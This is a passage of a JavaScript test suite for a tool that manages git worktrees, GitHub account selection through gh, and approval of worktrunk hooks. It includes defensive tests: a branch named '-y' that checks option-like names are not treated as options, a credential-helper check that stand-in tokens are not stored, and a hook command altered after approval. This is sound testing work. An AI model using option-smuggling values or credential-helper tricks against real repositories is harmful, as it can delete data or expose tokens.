      const gone = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.gone });
      expect(await loadPulls(gone.flowHost(), GITHUB, null, 100, { via: null, account: "kim" })).toMatchObject({
        value: { account: "ana" },
      });
      expect(ran(gone).filter((line) => line.includes("repo view"))).toEqual([
        "as lee: gh repo view acme/app --json viewerPermission",
        "as ana: gh repo view acme/app --json viewerPermission",
      ]);
      const elsewhere = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
      expect(await loadPulls(elsewhere.flowHost(), GITHUB, null, 100, { via: "nas", account: "lee" })).toMatchObject({
        value: { account: "kim" },
      });
    });

    test("of accounts with the same access, the one that owns a remote of the clone wins, else the active one", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.tied });
      expect(await loadPulls(app.flowHost(), GITHUB, null, 100, null)).toMatchObject({ value: { account: "kim" } });
      expect(await loadPulls(app.flowHost(), LEE_GITHUB, null, 100, null)).toMatchObject({ value: { account: "lee" } });
    });

    test("when no account can see the repo, it is the active account's answer that fails the read", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.blind });
      expect(await loadPulls(app.flowHost(), GITHUB, null, 100, null)).toMatchObject({
        ok: false,
        error: { kind: "program", invocation: { program: "gh", account: "lee" }, outcome: { kind: "exited", code: 1 } },
      });
      expect(ran(app).some((line) => line.includes("pr list"))).toBe(false);
    });

    test("an account whose token gh cannot give fails the read, and gh never runs as the active account in its place", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.tokenless });
      const read = await loadPulls(app.flowHost(), GITHUB, null, 100, { via: null, account: "kim" });
      expect(read).toMatchObject({
        ok: false,
        error: { kind: "program", invocation: { program: "gh", account: "kim" }, outcome: { kind: "exited", code: 1 } },
      });
      expect(await Bun.file(join(accounts.tokenless, "calls")).text()).not.toContain("pr list");
      await noToken(app, read, accounts.tokenless);
    });

    test("a gh before 2.81, or one whose token comes from the environment, runs as it would, with no account chosen", async () => {
      const old = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.old });
      expect(await loadPulls(old.flowHost(), GITHUB, null, 100, null)).toMatchObject({ ok: true, value: { status: "on", account: null } });
      expect(ran(old)).toEqual(["gh auth status --hostname github.com --json hosts", "gh auth status --hostname github.com", ...LISTS]);
      const environment = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.environment });
      expect(await loadPulls(environment.flowHost(), GITHUB, null, 100, null)).toMatchObject({ value: { account: null } });
      expect(ran(environment)).toEqual(["gh auth status --hostname github.com --json hosts", ...LISTS]);
    });

    test("on a connected machine, gh there chooses among its own accounts, and git there downloads as it", async () => {
      const app = onGitHub({ nas: { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two } }, WITHOUT_GH);
      expect(await loadPulls(app.flowHost(), GITHUB, "nas", 100, null)).toMatchObject({ value: { via: "nas", account: "kim" } });
      expect(await fetchRemotes(app.flowHost(), await ghRepo(app, "nas"), "kim")).toMatchObject({ ok: true });
      expect(ran(app).at(-1)).toBe("as kim: git fetch --all --prune");
    });

    test("a pull request's space, a remote branch's and the background fetch download as the account, over https only", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
      await pushed("main", "as kim", "refs/heads/feat/as-kim", "refs/pull/13/head");
      const pull = /** @type {const} */ ({ kind: "pull", number: 13, github: GITHUB, via: null, account: "kim" });
      const created = await createSpace(app.flowHost(), engine, asked(await ghRepo(app), pull), QUIET, NEVER);
      expect(created).toEqual({ ok: true, value: null });
      await holds(checkoutOf(clone, "feat-as-kim"), "refs/pull/13/head");
      await pushed("main", "remote only", "refs/heads/feat/far-off");
      const remote = /** @type {const} */ ({ kind: "remote", remote: "origin", branch: "feat/far-off", account: "kim" });
      expect(await createSpace(app.flowHost(), engine, asked(await ghRepo(app), remote), QUIET, NEVER)).toEqual({ ok: true, value: null });
      const fetched = await fetchRemotes(app.flowHost(), await ghRepo(app), "kim");
      expect(fetched).toMatchObject({ ok: true });
      const lines = ran(app);
      expect(lines.some((line) => line.startsWith("as kim: gh pr view 13 "))).toBe(true);
      expect(lines.filter((line) => line.includes("fetch")).every((line) => line.startsWith("as kim: git fetch"))).toBe(true);
      expect(lines.filter((line) => line.includes("fetch")).length).toBeGreaterThanOrEqual(3);
      expect(lines.at(-1)).toBe("as kim: git fetch --all --prune");
      for (const [program, ...args] of app.programs.filter(
        ([program, , script]) => program === "sh" && script?.endsWith('exec git "$@"'),
      )) {
        expect([program, ...args.slice(4, 7)]).toEqual(["sh", "-c", "credential.https://github.com.helper=", "-c"]);
        expect(args[7]).toStartWith("credential.https://github.com.helper=!f() {");
      }
      await noToken(app, [created, fetched], accounts.two);

      const asItWould = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
      expect(await fetchRemotes(asItWould.flowHost(), await ghRepo(asItWould), null)).toMatchObject({ ok: true });
      const today = /** @type {const} */ ({ ...pull, account: null });
      expect(await createSpace(asItWould.flowHost(), engine, asked(await ghRepo(asItWould), today), QUIET, NEVER)).toEqual({
        ok: true,
        value: null,
      });
      expect(asItWould.programs.some(([program]) => program === "sh")).toBe(false);
    });

    test("a clone whose remote is written as ssh downloads as git would, with no account, while gh still runs as it", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
      const read = await ghRepo(app, null, sshClone);
      if (read.github === null) {
        throw new Error("The ssh clone is not on GitHub.");
      }
      expect(read.github).toMatchObject({ ssh: true, remotes: { origin: "git@github.com:acme/app.git" } });
      const pull = /** @type {const} */ ({ kind: "pull", number: 6, github: read.github, via: null, account: "kim" });
      expect(await createSpace(app.flowHost(), engine, asked(read, pull), QUIET, NEVER)).toEqual({ ok: true, value: null });
      await holds(checkoutOf(sshClone, "feat-same"), "refs/heads/feat/same");
      expect(await fetchRemotes(app.flowHost(), await ghRepo(app, null, sshClone), "kim")).toMatchObject({ ok: true });
      const lines = ran(app);
      expect(lines).toContain("git fetch --all --prune");
      expect(lines.filter((line) => line.includes("fetch")).every((line) => line.startsWith("git fetch"))).toBe(true);
      expect(lines.some((line) => line.startsWith("as kim: gh pr view 6 "))).toBe(true);
    });

    test("on a first open, a fetch refused to the active account is not shown, and is made again as the pull requests' one", async () => {
      const top = join(root, name, "first-open");
      await mkdir(top, { recursive: true });
      const github = join(top, "github");
      await writeFile(
        github,
        [
          "#!/bin/sh",
          "# Serves acme/app as GitHub does a private repo: only to the token git's own sign-in gives for kim.",
          "token=$(printf 'protocol=https\\nhost=github.com\\n\\n' | git credential fill 2>/dev/null | sed -n 's/^password=//p')",
          'if [ "$token" != stand-in-token-for-kim ]; then',
          "  printf \"remote: Repository not found.\\nfatal: repository 'https://github.com/acme/app.git/' not found\\n\" >&2",
          "  exit 128",
          "fi",
          'exec git "$1" "$2"',
          "",
        ].join("\n"),
      );
      await chmod(github, 0o755);
      const folder = join(top, "app");
      await git(top, "clone", "--quiet", join(hub, "acme", "app.git"), folder);
      await git(folder, "remote", "set-url", "origin", "https://github.com/acme/app.git");
      await git(folder, "config", `url.ext::${github} %s ${hub}/.insteadOf`, "https://github.com/");
      const app = onGitHub(
        {},
        { ...ISOLATED, GIT_ALLOW_PROTOCOL: "file:ext", GIT_ASKPASS: "", GIT_TERMINAL_PROMPT: "0", SPACR_GH_FIXTURES: accounts.hidden },
      );
      const host = app.flowHost();
      /**
       * @param {import("../../mods/spacr/state/reducer.js").State} state
       * @param {import("../../mods/spacr/state/reducer.js").Answer} answer
       */
      const answered = (state, answer) => reduce(state, { kind: "answer", generation: state.generation, answer }, app.live, Date.now());
      /**
       * @param {import("../../mods/spacr/state/reducer.js").Effect[]} effects
       * @returns {Promise<import("../../mods/spacr/state/reducer.js").Answer>}  What the fetch among them comes to, as main.js sends it.
       */
      const fetchOf = async (effects) => {
        const effect = effects.find((each) => each.kind === "fetch");
        if (effect?.kind !== "fetch") {
          throw new Error("Nothing was fetched.");
        }
        const fetched = await fetchRemotes(host, effect.repo, effect.account);
        return fetched.ok ? { kind: "fetched" } : { kind: "fetch-failed", failure: fetched.error };
      };

      const { config } = parseConfig(null);
      const read = answered(INITIAL_STATE, {
        kind: "read",
        repo: await ghRepo(app, null, folder),
        folder,
        config,
        problems: [],
        repoFile: null,
      });
      const pulls = read.effects.find((effect) => effect.kind === "pulls");
      if (pulls?.kind !== "pulls") {
        throw new Error("The pull requests were not asked for.");
      }
      expect(pulls.remembered).toBeNull();
      const first = await fetchOf(read.effects);
      expect(first).toMatchObject({
        kind: "fetch-failed",
        failure: { invocation: { program: "git", args: ["fetch", "--all", "--prune"] } },
      });
      expect(JSON.stringify(first)).toContain("Repository not found");
      const failed = answered(read.state, first);
      expect(failed.state.banner).toBeNull();
      expect(reduce(failed.state, { kind: "banner-details" }, app.live, Date.now()).state.sheet).toBeNull();

      const listed = await loadPulls(host, pulls.github, pulls.machine, pulls.limit, pulls.remembered);
      if (!listed.ok) {
        throw new Error("The pull requests could not be read.");
      }
      expect(listed.value).toMatchObject({ status: "on", via: null, account: "kim" });
      const chosen = answered(failed.state, { kind: "pulls", pulls: listed.value });
      expect(chosen.state).toMatchObject({ banner: null, fetching: true, fetchedAs: "kim" });
      const again = await fetchOf(chosen.effects);
      expect(again).toEqual({ kind: "fetched" });
      expect(ran(app).at(-1)).toBe("as kim: git fetch --all --prune");
      expect(answered(chosen.state, again).state).toMatchObject({ banner: null, sheet: null });
    });

    test("git asks gh for the account's token alone: the person's own helper neither answers for github.com nor stores the token", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
      expect(await fetchRemotes(app.flowHost(), await ghRepo(app), "kim")).toMatchObject({ ok: true });
      const [, ...wrapped] = app.programs.find(([program]) => program === "sh") ?? [];
      expect(wrapped.slice(-3)).toEqual(["fetch", "--all", "--prune"]);
      const top = join(root, name, "credentials");
      await mkdir(top, { recursive: true });
      const recorded = join(top, "own-helper");
      const sealed = join(top, "gitconfig");
      await writeFile(sealed, `[credential]\n\thelper = "!f() { echo $1 >> ${recorded}; cat >> ${recorded}; }; f"\n`);
      /**
       * @param {string} fixtures
       * @param {string[]} args  What git is asked, after how spacr runs it as kim.
       * @param {string} input
       */
      const credential = async (fixtures, args, input) => {
        const child = Bun.spawn(["sh", ...wrapped.slice(0, -3), ...args], {
          cwd: clone,
          env: {
            PATH: `${STAND_IN_GH}:${Bun.env["PATH"] ?? ""}`,
            HOME: top,
            LC_ALL: "C",
            SPACR_GH_FIXTURES: fixtures,
            GIT_CONFIG_GLOBAL: sealed,
            GIT_CONFIG_SYSTEM: "/dev/null",
            GIT_CONFIG_NOSYSTEM: "1",
            GIT_TERMINAL_PROMPT: "0",
          },
          stdin: new Blob([input]),
          stdout: "pipe",
          stderr: "pipe",
        });
        const [stdout, stderr, code] = await Promise.all([
          new Response(child.stdout).text(),
          new Response(child.stderr).text(),
          child.exited,
        ]);
        return { stdout, stderr, code };
      };
      const github = "protocol=https\nhost=github.com\n\n";
      expect(await credential(accounts.two, ["credential", "fill"], github)).toMatchObject({
        code: 0,
        stdout: `protocol=https\nhost=github.com\nusername=x-access-token\npassword=${TOKEN}kim\n`,
      });
      const answer = `protocol=https\nhost=github.com\nusername=x-access-token\npassword=${TOKEN}kim\n\n`;
      expect(await credential(accounts.two, ["credential", "approve"], answer)).toMatchObject({ code: 0 });
      expect(await credential(accounts.two, ["credential", "reject"], answer)).toMatchObject({ code: 0 });
      expect(await Bun.file(recorded).exists()).toBe(false);
      const refused = await credential(accounts.tokenless, ["credential", "fill"], github);
      expect(refused).toMatchObject({ code: 128, stdout: "" });
      expect(refused.stderr).toContain("told us to quit");
      expect(await Bun.file(recorded).exists()).toBe(false);
      expect(await credential(accounts.two, ["credential", "fill"], "protocol=https\nhost=gitlab.com\n\n")).toMatchObject({ code: 128 });
      expect(await Bun.file(recorded).text()).toStartWith("get\n");
    });
  });
});

describe.each(ENGINES)("removing a space with the $name engine", ({ name, engine, removing }) => {
  /** @type {string} */
  let clone;
  let made = 0;

  /**
   * A checkout of a new branch `work` in a fresh clone, one commit ahead of
   * `main`; the commit is pushed unless told otherwise.
   *
   * @param {{ pushed?: boolean }} [options]
   */
  async function scene({ pushed = true } = {}) {
    made += 1;
    clone = await cloned(`${name}-remove-${String(made)}`);
    const checkout = join(root, `${name}-work-${String(made)}`);
    await git(clone, "worktree", "add", "--quiet", "-b", "work", checkout, "main");
    await writeFile(join(checkout, "work.txt"), "work\n");
    await git(checkout, "add", ".");
    await git(checkout, "commit", "--quiet", "--message=the work");
    if (pushed) {
      await git(checkout, "push", "--quiet", "--set-upstream", "origin", "work");
    }
    const app = fakeApp();
    const read = await repo(clone);
    const listed = read.checkouts.find((each) => each.branch === "work");
    if (listed === undefined) {
      throw new Error("The test checkout is not listed.");
    }
    return { app, repo: read, checkout: listed, path: checkout };
  }

  /** @param {string} branch */
  async function hasBranch(branch) {
    return (await git(clone, "branch", "--list", branch)) !== "";
  }

  test("clean and pushed: the space is closed, the checkout removed without force, and the branch stays", async () => {
    const { app, repo: read, checkout, path } = await scene();
    const space = await openSpace(app, path);
    await openSpace(app, clone);
    /** @type {string[]} */
    const steps = [];
    expect(await readRemoveChecks(app.flowHost(), engine, read, checkout)).toMatchObject({
      ok: true,
      value: {
        changes: { changed: 0, untracked: 0 },
        unpushed: { total: 0, commits: [] },
        unmerged: { total: 1, commits: [{ subject: "the work" }] },
        submodules: [],
        unpushedSubmodules: [],
        unapproved: [],
        hooks: [],
      },
    });
    app.programs.length = 0;
    const request = { repo: read, checkout, spaces: [space], gone: false, force: false, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["close", "remove"]);
    expect(app.commands.at(-1)).toEqual({ name: "space.close", args: { id: space, confirmed: true } });
    expect(app.live.spaces.map((each) => each.folder)).toEqual([clone]);
    expect(app.programs).toEqual([removing(clone, path)]);
    expect(await exists(path)).toBe(false);
    expect(await hasBranch("work")).toBe(true);
  });

  test("no space: only the checkout is removed, and the app is not asked for anything", async () => {
    const { app, repo: read, checkout, path } = await scene();
    /** @type {string[]} */
    const steps = [];
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["remove"]);
    expect(app.commands).toEqual([]);
    expect(await exists(path)).toBe(false);
  });

  test.each([
    ["a changed file", "work.txt", { changed: 1, untracked: 0 }],
    ["a file git does not know", "scratch.txt", { changed: 0, untracked: 1 }],
  ])("dirty with %s: without force git refuses and nothing is lost; with force it is removed", async (_what, file, changes) => {
    const { app, repo: read, checkout, path } = await scene();
    await writeFile(join(path, file), "not committed\n");
    expect(await readRemoveChecks(app.flowHost(), engine, read, checkout)).toMatchObject({ ok: true, value: { changes } });
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("delete") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "remove", done: [], failure: { kind: "program", outcome: { kind: "exited" } } },
    });
    expect(await Bun.file(join(path, file)).text()).toBe("not committed\n");
    expect(await hasBranch("work")).toBe(true);

    expect(await removeSpace(app.flowHost(), engine, { ...request, force: true, branch: "keep" }, QUIET, NEVER)).toEqual({
      ok: true,
      value: null,
    });
    expect(await exists(path)).toBe(false);
    expect(await hasBranch("work")).toBe(true);
  });

  test("unpushed: the checks list the commits, and removing the checkout keeps them on the branch", async () => {
    const { app, repo: read, checkout, path } = await scene({ pushed: false });
    const tip = await git(clone, "rev-parse", "work");
    expect(await readRemoveChecks(app.flowHost(), engine, read, checkout)).toMatchObject({
      ok: true,
      value: { unpushed: { total: 1, commits: [{ subject: "the work" }] }, unmerged: { total: 1 } },
    });
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(await exists(path)).toBe(false);
    expect(await git(clone, "rev-parse", "work")).toBe(tip);
  });

  test("deleting the branch: the plain delete refuses unmerged, unpushed work and leaves the branch; only the confirmed one deletes it", async () => {
    const { app, repo: read, checkout } = await scene({ pushed: false });
    /** @type {string[]} */
    const steps = [];
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("delete") };
    expect(await removeSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER)).toMatchObject({
      ok: false,
      error: { step: "branch", done: ["remove"], failure: { kind: "program", invocation: { args: ["branch", "-d", "--", "work"] } } },
    });
    expect(steps).toEqual(["remove", "branch"]);
    expect(await hasBranch("work")).toBe(true);

    const second = await scene({ pushed: false });
    const confirmed = {
      repo: second.repo,
      checkout: second.checkout,
      spaces: [],
      gone: false,
      force: false,
      branch: /** @type {const} */ ("delete-unmerged"),
    };
    expect(await removeSpace(second.app.flowHost(), engine, confirmed, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(second.app.programs.at(-1)).toEqual(["git", "branch", "-D", "--", "work"]);
    expect(await hasBranch("work")).toBe(false);
  });

  test("deleting a branch whose work is pushed needs no force", async () => {
    const { app, repo: read, checkout } = await scene();
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("delete") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.programs.at(-1)).toEqual(["git", "branch", "-d", "--", "work"]);
    expect(await hasBranch("work")).toBe(false);
  });

  test("a branch named like an option is deleted as a name: that branch goes, and nothing else", async () => {
    made += 1;
    clone = await cloned(`${name}-remove-${String(made)}`);
    const path = join(root, `${name}-dash-${String(made)}`);
    await git(clone, "worktree", "add", "--quiet", "-b", "dash", path, "main");
    await git(clone, "update-ref", "refs/heads/-y", "dash");
    await git(path, "symbolic-ref", "HEAD", "refs/heads/-y");
    await git(clone, "branch", "--quiet", "-D", "dash");
    const read = await repo(clone);
    const checkout = read.checkouts.find((each) => each.branch === "-y");
    if (checkout === undefined) {
      throw new Error("The checkout of -y is not listed.");
    }
    const before = (await git(clone, "for-each-ref", "--format=%(refname)", "refs/heads")).split("\n").filter((ref) => ref !== "");
    const app = fakeApp();
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("delete") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.programs.at(-1)).toEqual(["git", "branch", "-d", "--", "-y"]);
    expect(await exists(path)).toBe(false);
    const after = (await git(clone, "for-each-ref", "--format=%(refname)", "refs/heads")).split("\n").filter((ref) => ref !== "");
    expect(after).toEqual(before.filter((ref) => ref !== "refs/heads/-y"));
  });

  test("the main checkout is refused before anything runs, whatever was asked", async () => {
    const { app, repo: read } = await scene();
    const space = await openSpace(app, clone);
    app.commands.length = 0;
    const request = {
      repo: read,
      checkout: { path: clone, branch: "main" },
      spaces: [space],
      gone: false,
      force: true,
      branch: /** @type {const} */ ("delete-unmerged"),
    };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({
      ok: false,
      error: { step: "remove", done: [], failure: { kind: "main-checkout" } },
    });
    expect(app.programs).toEqual([]);
    expect(app.commands).toEqual([]);
    expect(app.live.spaces).toHaveLength(1);
    expect(await exists(join(clone, "web", "index.txt"))).toBe(true);
    expect(await hasBranch("main")).toBe(true);
  });

  test("a checkout whose folder is gone is listed as missing, and removing it cleans up git's record", async () => {
    const { app, path } = await scene();
    await rm(path, { recursive: true });
    const read = await repo(clone);
    const missing = read.checkouts.find((each) => each.branch === "work");
    expect(missing).toMatchObject({ path, missing: true });
    if (missing === undefined) {
      return;
    }
    expect(await readRemoveChecks(app.flowHost(), engine, read, missing)).toMatchObject({
      ok: true,
      value: { changes: { changed: 0, untracked: 0 } },
    });
    const request = { repo: read, checkout: missing, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect((await repo(clone)).checkouts.map((each) => each.branch)).toEqual(["main"]);
    expect(await hasBranch("work")).toBe(true);
  });

  test("a locked checkout is listed as locked, and git refuses to remove it", async () => {
    const { app, path } = await scene();
    await git(clone, "worktree", "lock", "--reason", "on a usb disk", path);
    const read = await repo(clone);
    const locked = read.checkouts.find((each) => each.branch === "work");
    expect(locked).toMatchObject({ locked: "on a usb disk" });
    const request = {
      repo: read,
      checkout: { path, branch: "work" },
      spaces: [],
      gone: false,
      force: false,
      branch: /** @type {const} */ ("keep"),
    };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "remove", failure: { kind: "program", outcome: { kind: "exited" } } },
    });
    expect(await exists(path)).toBe(true);
  });

  test("submodules: the checks name them and the ones with unpushed commits, and git removes such a checkout only when forced", async () => {
    const { app, repo: read, checkout, path } = await scene();
    const library = await cloned(`${name}-library-${String(made)}`);
    await git(path, "submodule", "--quiet", "add", library, "lib");
    await git(path, "commit", "--quiet", "--message=add lib");
    await git(path, "push", "--quiet");
    expect(await readRemoveChecks(app.flowHost(), engine, read, checkout)).toMatchObject({
      ok: true,
      value: { changes: { changed: 0, untracked: 0 }, unpushed: { total: 0 }, submodules: ["lib"], unpushedSubmodules: [] },
    });
    await writeFile(join(path, "lib", "local.txt"), "local\n");
    await git(join(path, "lib"), "add", ".");
    await git(join(path, "lib"), "commit", "--quiet", "--message=local only");
    expect(await readRemoveChecks(app.flowHost(), engine, read, checkout)).toMatchObject({
      ok: true,
      value: { submodules: ["lib"], unpushedSubmodules: ["lib"] },
    });
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({ ok: false, error: { step: "remove" } });
    expect(await exists(join(path, "lib", "local.txt"))).toBe(true);
    expect(await removeSpace(app.flowHost(), engine, { ...request, force: true }, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(await exists(path)).toBe(false);
  });

  test("stopped before it began: nothing is closed and nothing is removed", async () => {
    const { app, repo: read, checkout, path } = await scene();
    const space = await openSpace(app, path);
    app.commands.length = 0;
    const request = { repo: read, checkout, spaces: [space], gone: false, force: true, branch: /** @type {const} */ ("delete-unmerged") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, () => true)).toEqual({
      ok: false,
      error: { step: "close", done: [], failure: { kind: "stopped" } },
    });
    expect(app.commands).toEqual([]);
    expect(await exists(path)).toBe(true);
    expect(await hasBranch("work")).toBe(true);
  });

  test("a space the app does not close stops the remove before git is asked", async () => {
    const { app, repo: read, checkout, path } = await scene();
    const space = await openSpace(app, path);
    app.withoutEffect.add("space.close");
    app.programs.length = 0;
    const request = { repo: read, checkout, spaces: [space], gone: false, force: false, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "close", done: [], failure: { kind: "command-unseen", name: "space.close" } },
    });
    expect(app.programs).toEqual([]);
    expect(await exists(path)).toBe(true);
  });

  test("git is not asked to remove the checkout until the programs of the closed space have ended", async () => {
    const { app, repo: read, checkout, path } = await scene();
    const space = await openSpace(app, path);
    const [terminal = ""] = app.live.running;
    app.lingering.add(terminal);
    const request = { repo: read, checkout, spaces: [space], gone: false, force: false, branch: /** @type {const} */ ("keep") };
    const removed = removeSpace(app.flowHost(), engine, request, QUIET, NEVER);
    await app.parked;
    expect(app.live.spaces).toEqual([]);
    expect(app.live.running).toEqual([terminal]);
    expect(app.programs).toEqual([]);
    expect(await exists(path)).toBe(true);

    app.end(terminal);
    expect(await removed).toEqual({ ok: true, value: null });
    expect(app.programs).toEqual([removing(clone, path)]);
    expect(await exists(path)).toBe(false);
  });

  test("every space that shows the checkout is closed before it is removed", async () => {
    const { app, repo: read, checkout, path } = await scene();
    const spaces = [await openSpace(app, path), await openSpace(app, path)];
    await openSpace(app, clone);
    const paths = read.checkouts.map((each) => each.path);
    expect(spacesShowing(app.live, null, paths, path).map((each) => each.id)).toEqual(spaces);
    const request = { repo: read, checkout, spaces, gone: false, force: false, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.commands.slice(-2)).toEqual(spaces.map((id) => ({ name: "space.close", args: { id, confirmed: true } })));
    expect(app.live.spaces.map((each) => each.folder)).toEqual([clone]);
    expect(await exists(path)).toBe(false);
  });

  test("commits the branch's upstream lacks count as unmerged though the default branch has them: git's plain delete refuses, and what is left is only the branch", async () => {
    const { app, repo: read, checkout, path } = await scene();
    await writeFile(join(path, "later.txt"), "later\n");
    await git(path, "add", ".");
    await git(path, "commit", "--quiet", "--message=later");
    await git(clone, "merge", "--quiet", "--ff-only", "work");
    await git(clone, "push", "--quiet", "origin", "main");
    expect(await readRemoveChecks(app.flowHost(), engine, read, checkout)).toMatchObject({
      ok: true,
      value: { unpushed: { total: 0, commits: [] }, unmerged: { total: 1, commits: [{ subject: "later" }] } },
    });
    const request = { repo: read, checkout, spaces: [], gone: false, force: false, branch: /** @type {const} */ ("delete") };
    expect(await removeSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "branch", done: ["remove"], failure: { kind: "program", invocation: { args: ["branch", "-d", "--", "work"] } } },
    });
    expect(await exists(path)).toBe(false);
    expect(await hasBranch("work")).toBe(true);

    /** @type {string[]} */
    const steps = [];
    app.programs.length = 0;
    const left = { ...request, gone: true, branch: /** @type {const} */ ("delete-unmerged") };
    expect(await removeSpace(app.flowHost(), engine, left, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["branch"]);
    expect(app.programs).toEqual([["git", "branch", "-D", "--", "work"]]);
    expect(await hasBranch("work")).toBe(false);
  });
});

describe.skipIf(!WT_INSTALLED)("the repo's own commands in worktrunk", () => {
  /**
   * A clone with a branch `work`, whose worktrunk config runs a command as a
   * checkout is made and another as one is removed.
   *
   * @param {string} name
   */
  async function hooked(name) {
    const clone = await cloned(name);
    await mkdir(join(clone, ".config"));
    await writeFile(join(clone, ".config", "wt.toml"), 'pre-start = "touch started"\npre-remove = "touch removing"\n');
    await git(clone, "add", ".");
    await git(clone, "commit", "--quiet", "--message=hooks");
    await git(clone, "branch", "work");
    return repo(clone);
  }

  /**
   * Approves the repo's commands, as the person does in a terminal.
   *
   * @param {string} clone
   */
  async function approve(clone) {
    const child = Bun.spawn(["wt", "-C", clone, "config", "approvals", "add", "--yes"], {
      env: { ...Bun.env, ...ownHome() },
      stdin: "ignore",
      stdout: "ignore",
      stderr: "pipe",
    });
    if ((await child.exited) !== 0) {
      throw new Error(`wt did not approve: ${await new Response(child.stderr).text()}`);
    }
  }

  /** @param {import("../../mods/spacr/core/git.js").Repo} read */
  async function work(read) {
    const listed = (await repo(read.main)).checkouts.find((each) => each.branch === "work");
    if (listed === undefined) {
      throw new Error("The checkout of work is not listed.");
    }
    return listed;
  }

  test("not approved: the create stops while planning, names them, and nothing is made or run", async () => {
    const read = await hooked("hooked-create");
    const app = fakeApp();
    expect(await createSpace(app.flowHost(), worktrunkEngine, asked(read, { kind: "branch", branch: "work" }), QUIET, NEVER)).toEqual({
      ok: false,
      error: {
        step: "plan",
        done: [],
        failure: { kind: "unapproved-hooks", machine: null, folder: read.main, hooks: [{ phase: "pre-start", command: "touch started" }] },
        made: null,
      },
    });
    expect(app.programs.some((program) => program.includes("switch"))).toBe(false);
    expect(await exists(`${read.main}.work`)).toBe(false);
    expect(app.commands).toEqual([]);
  });

  test("changed after it was approved: the create stops while planning, names the new command, and nothing is made or run", async () => {
    const read = await hooked("hooked-changed");
    await approve(read.main);
    const changed = "touch started && touch more";
    await writeFile(join(read.main, ".config", "wt.toml"), `pre-start = "${changed}"\npre-remove = "touch removing"\n`);
    const app = fakeApp();
    expect(await createSpace(app.flowHost(), worktrunkEngine, asked(read, { kind: "branch", branch: "work" }), QUIET, NEVER)).toEqual({
      ok: false,
      error: {
        step: "plan",
        done: [],
        failure: { kind: "unapproved-hooks", machine: null, folder: read.main, hooks: [{ phase: "pre-start", command: changed }] },
        made: null,
      },
    });
    expect(app.programs.some((program) => program.includes("switch"))).toBe(false);
    expect(await exists(`${read.main}.work`)).toBe(false);
    expect(await exists(join(read.main, "more"))).toBe(false);
    expect(app.commands).toEqual([]);
  });

  test("not approved: the checks of a remove name them, and worktrunk itself refuses to run them", async () => {
    const read = await hooked("hooked-remove");
    const path = `${read.main}.work`;
    await git(read.main, "worktree", "add", "--quiet", path, "work");
    const app = fakeApp();
    expect(await readRemoveChecks(app.flowHost(), worktrunkEngine, read, await work(read))).toMatchObject({
      ok: true,
      value: { unapproved: [{ phase: "pre-remove", command: "touch removing" }] },
    });
    const request = {
      repo: read,
      checkout: { path, branch: "work" },
      spaces: [],
      gone: false,
      force: true,
      branch: /** @type {const} */ ("keep"),
    };
    expect(await removeSpace(app.flowHost(), worktrunkEngine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "remove", failure: { kind: "program", outcome: { kind: "exited", code: 1 } } },
    });
    expect(await exists(path)).toBe(true);
    expect(await exists(join(path, "removing"))).toBe(false);
  });

  test("approved in a terminal, they are named before they run, and run in the checkout as it is made and as it is removed", async () => {
    const read = await hooked("hooked-approved");
